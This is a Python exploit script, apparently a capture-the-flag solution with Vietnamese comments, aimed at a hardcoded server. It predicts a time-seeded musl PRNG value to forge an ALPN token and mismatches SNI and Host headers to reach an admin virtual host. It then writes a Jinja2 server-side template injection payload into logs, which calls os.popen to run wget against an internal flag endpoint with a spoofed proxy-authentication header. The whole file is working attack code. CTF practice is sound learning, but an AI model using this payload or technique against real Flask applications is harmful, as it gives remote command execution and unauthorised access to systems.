import ssl
import socket
import time
import re

TARGET_HOST = "46.225.117.62" 
TARGET_PORT = 30003       

def get_musl_alpn_by_window(window):
    seed = (window - 1) & 0xFFFFFFFF
    def musl_rand():
        nonlocal seed
        seed = (6364136223846793005 * seed + 1) & 0xFFFFFFFFFFFFFFFF
        return seed >> 33

    r1 = musl_rand()
    r2 = musl_rand()
    r3 = musl_rand()
    return f"ctf-{r1:08x}-{r2:08x}-{r3:08x}"

def send_request(alpn, sni, host_header, method="GET", path="/", body=None):
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    context.set_alpn_protocols([alpn])
    
    try:
        s = socket.create_connection((TARGET_HOST, TARGET_PORT), timeout=5)
        ss = context.wrap_socket(s, server_hostname=sni)
        
        req = f"{method} {path} HTTP/1.1\r\n"
        req += f"Host: {host_header}\r\n"
        if body:
            req += f"Content-Length: {len(body)}\r\n"
            req += "Connection: close\r\n\r\n"
            req += body
        else:
            req += "Connection: close\r\n\r\n"
            
        ss.sendall(req.encode())
        
        res = b""
        while True:
            data = ss.recv(4096)
            if not data:
                break
            res += data
        ss.close()
        return res.decode(errors="ignore")
    except Exception as e:
        return f"Error: {e}"

# 1. Tìm đúng ALPN bằng cách xử lý hao hụt thời gian (Clock Drift)
print("[*] Brute-forcing ALPN window to handle Clock Drift...")
base_window = int(time.time()) // 300
correct_alpn = None

for offset in range(-15, 16):  # Tìm kiếm trong khoảng ± 75 phút
    test_window = base_window + offset
    test_alpn = get_musl_alpn_by_window(test_window)
    
    # Thử check /clean, nếu thành công server sẽ nhả ra "CLEANED"
    res = send_request(test_alpn, sni="challenge.com", host_header="admin.challenge.com", method="GET", path="/clean")
    
    if "CLEANED" in res:
        correct_alpn = test_alpn
        print(f"[+] FOUND valid ALPN: {correct_alpn} (Time offset: {offset})")
        break

if not correct_alpn:
    print("[-] Proxy is completely rejecting us. Is the server running correctly?")
    exit(1)

# 2. Xóa các file log rác cũ
print("[*] Logs cleaned!")

# 3. Sử dụng Payload SSTI an toàn cho Flask 3.0.0
print("[*] Poisoning the log with SSTI payload...")
# Dùng cấu trúc config.__class__.__init__.__globals__ sẽ không bị chết app
payload = """{{ config.__class__.__init__.__globals__['os'].popen("wget -qO- --header='X-Proxy-Authenticated: true' http://127.0.0.1:5000/flag").read() }}"""
send_request(correct_alpn, sni="challenge.com", host_header="challenge.com", method="POST", path="/", body=payload)

# 4. Truy cập admin-app để thực thi lệnh gọi ngược về Cờ
print("[*] Triggering SSTI to get the flag...")
response = send_request(correct_alpn, sni="challenge.com", host_header="admin.challenge.com", method="GET", path="/logs")

# 5. Lọc và lấy Cờ
match = re.search(r'\{"flag":\s*"[^"]+"\}', response)
if match:
    print(f"\n[+] SUCCESS! Flag found: {match.group(0)}")
else:
    print("\n[-] Something went wrong! Here is the RAW response from the server:")
    print("-" * 50)
    print(response.strip()[:1000]) # Chỉ in 1000 kí tự đầu tránh ngợp màn hình
    print("-" * 50)